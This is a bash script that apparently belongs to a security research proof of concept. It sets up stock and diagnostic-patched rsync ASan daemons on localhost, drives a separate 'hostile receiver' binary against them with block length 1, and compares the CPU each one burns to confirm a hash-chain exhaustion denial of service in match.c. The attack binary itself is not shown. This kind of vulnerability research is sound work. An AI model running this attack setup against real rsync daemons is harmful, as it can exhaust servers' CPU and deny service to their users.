#!/bin/bash
# ---------------------------------------------------------------------------
# Patch A/B check: A/B closure for the mitigation-bypass finding.
#
#   A = STOCK rsync 3.5.2 ASan daemon (unmodified source)
#   B = same source with ONE diagnostic change in match.c hash_search():
#       the "&& k > 1" gate is dropped and a minimum skip distance is used,
#       so blength=1 can no longer force a full hash-chain walk per byte.
#
# Both daemons serve the SAME public read-only module and the SAME hostile
# receiver binary / checksum stream. cpuwatch now records each PID's cmdline
# so we can prove the CPU is burned by the daemon's forked connection child,
# not by the hostile client.
#
# The diagnostic patch is a MITIGATION, not a proposed upstream fix; it exists
# only to establish causality.  Skipped bytes are sent literally, so transfer
# correctness is unchanged (same property as the upstream skip).
# ---------------------------------------------------------------------------
set -u
R=WORK
W=$R/work
P=$R/poc/rsync_r05
GOOD=$W/rsync-asan/rsync
FIXED=$W/rsync-r04-fixed
BAD=$W/rsync-r04-bad/rsync
EV=$P/evidence.txt

rm -rf "$P" "$FIXED"
mkdir -p "$P/pub" "$P/dest" "$P/logs" "$P/asan" "$P/cpu"
: > "$EV"
log(){ echo "$*" | tee -a "$EV"; }

log "=============================================================="
log "PATCH A/B CLOSURE  $(date -Iseconds)"
log "=============================================================="

# ------------------------------------------------------------ [1] fixed build
log ""
log "=== [1] build diagnostic-patched daemon ==="
cp -a "$W/rsync-asan" "$FIXED"
python3 - <<'PY'
p = "WORK/work/rsync-r04-fixed/match.c"
s = open(p).read()
old = """			if (++consecutive_false_offsets >= 4 && k > 1) {
				OFF_T skip = MIN((OFF_T)(k - 1), end - 1 - offset);"""
new = """			/* WB-FIX (diagnostic): the k > 1 gate disabled the collision
			 * skip entirely when a peer chose blength = 1, allowing a full
			 * MAX_CHAIN_LEN walk at every byte offset. Use a minimum skip
			 * distance so tiny block sizes stay bounded too. */
			if (++consecutive_false_offsets >= 4) {
				OFF_T skip = MIN((OFF_T)MAX(k - 1, 64), end - 1 - offset);"""
if old not in s:
    raise SystemExit("MATCH_C_ANCHOR_NOT_FOUND")
open(p, "w").write(s.replace(old, new, 1))
print("PATCH_OK")
PY
[ $? -eq 0 ] || { log "PATCH_FAIL"; exit 1; }
( cd "$FIXED" && make -j6 > "$P/logs/build_fixed.log" 2>&1 ) || {
    log "BUILD_FAIL"; tail -30 "$P/logs/build_fixed.log" | tee -a "$EV"; exit 1; }
log "BUILD_OK $FIXED/rsync"

# --------------------------------------------------------------- [2] fixtures
python3 - <<'PY'
p = "WORK/poc/rsync_r05"
open(p + "/pub/data.bin", "wb").write(b"A" * 65536)
open(p + "/dest/data.bin", "wb").write(b"B" * 65536)
PY

D_ASAN="detect_leaks=0:abort_on_error=1:symbolize=1:allocator_may_return_null=1:log_path=$P/asan/d_asan"
D_UBSAN="halt_on_error=0:print_stacktrace=1:log_path=$P/asan/d_ubsan"
C_ASAN="detect_leaks=0:abort_on_error=1:symbolize=1:allocator_may_return_null=1:log_path=$P/asan/c_asan"
C_UBSAN="halt_on_error=0:print_stacktrace=1:log_path=$P/asan/c_ubsan"
export ASAN_OPTIONS="$D_ASAN"
export UBSAN_OPTIONS="$D_UBSAN"

start_daemon(){
    BIN=$1; PORT=$2; TAG=$3
    CONF=$P/rsyncd.$TAG.conf
    cat > "$CONF" <<EOF
pid file = $P/rsyncd.$TAG.pid
port = $PORT
address = 127.0.0.1
use chroot = no
max connections = 8
log file = $P/logs/rsyncd.$TAG.log
transfer logging = no
[pub]
  path = $P/pub
  read only = yes
  uid = root
  gid = root
EOF
    "$BIN" --daemon --config="$CONF" --no-detach > "$P/logs/daemon.$TAG.log" 2>&1 &
    DPID=$!
    sleep 2
    if ! kill -0 "$DPID" 2>/dev/null; then
        log "DAEMON_FAIL tag=$TAG"; cat "$P/logs/daemon.$TAG.log"; exit 1
    fi
    log "DAEMON[$TAG] pid=$DPID bin=$BIN port=$PORT"
}

run_case(){
    LABEL=$1; PORT=$2; COUNT=$3; BL=$4
    python3 -c "open('$P/dest/data.bin','wb').write(b'B'*65536)"
    python3 "$R/poc/rsync_r04_cpuwatch.py" --out "$P/cpu/$LABEL.json" \
        > "$P/cpu/$LABEL.txt" 2>&1 &
    WPID=$!
    t0=$(date +%s.%N)
    timeout -k 3 90 env WB_ATTACK=1 WB_COUNT="$COUNT" WB_BLENGTH="$BL" \
        ASAN_OPTIONS="$C_ASAN" UBSAN_OPTIONS="$C_UBSAN" \
        "$BAD" -a --no-W --port="$PORT" \
        rsync://127.0.0.1/pub/data.bin "$P/dest/data.bin" \
        > "$P/logs/$LABEL.log" 2>&1
    rc=$?
    t1=$(date +%s.%N)
    kill -TERM "$WPID" 2>/dev/null; wait "$WPID" 2>/dev/null
    el=$(awk -v a="$t0" -v b="$t1" 'BEGIN{printf "%.2f", b-a}')
    python3 - "$LABEL" "$rc" "$el" "$P/cpu/$LABEL.json" <<'PY' | tee -a "$EV"
import json, sys
label, rc, el, f = sys.argv[1:5]
d = json.load(open(f))
daemon = [(p, v) for p, v in d["per_pid"].items() if "--daemon" in v["cmd"]]
client = [(p, v) for p, v in d["per_pid"].items() if "--no-W" in v["cmd"]]
dcpu = round(sum(v["cpu_sec"] for _, v in daemon), 3)
ccpu = round(sum(v["cpu_sec"] for _, v in client), 3)
print("%-26s rc=%-4s wall=%-7s total=%-7s DAEMON_CPU=%-7s CLIENT_CPU=%-7s" %
      (label, rc, el, d["cpu_total_sec"], dcpu, ccpu))
for p, v in daemon:
    if v["cpu_sec"] > 0.01:
        print("    daemon_pid=%s cpu=%s cmd=%s" % (p, v["cpu_sec"], v["cmd"][:110]))
for p, v in client:
    if v["cpu_sec"] > 0.01:
        print("    client_pid=%s cpu=%s cmd=%s" % (p, v["cpu_sec"], v["cmd"][:110]))
PY
}

# --------------------------------------------------------------- [3] A/B
log ""
log "=== [3] A/B matrix ==="
start_daemon "$GOOD" 8896 stock
run_case A_stock_bl1_n1024   8896 1024 1
run_case A_stock_bl704_n1024 8896 1024 704
kill -9 "$DPID" 2>/dev/null; sleep 1

start_daemon "$FIXED/rsync" 8897 fixed
run_case B_fixed_bl1_n1024   8897 1024 1
run_case B_fixed_bl704_n1024 8897 1024 704
kill -9 "$DPID" 2>/dev/null; sleep 1

# --------------------------------------------------------------- [4] summary
log ""
log "=== [4] sanitizer + integrity ==="
log "DAEMON_ASAN_LOGS=$(ls -1 "$P"/asan/d_asan.* 2>/dev/null | wc -l)"
log "DAEMON_UBSAN_LOGS=$(ls -1 "$P"/asan/d_ubsan.* 2>/dev/null | wc -l)"
log "CLIENT_ASAN_LOGS=$(ls -1 "$P"/asan/c_asan.* 2>/dev/null | wc -l)"
grep -hE 'AddressSanitizer|runtime error:' "$P"/logs/daemon.*.log | head -10 | tee -a "$EV"
log "--- stock vs fixed match.c diff ---"
diff -u "$W/rsync-asan/match.c" "$FIXED/match.c" | head -30 | tee -a "$EV"
log "DONE"
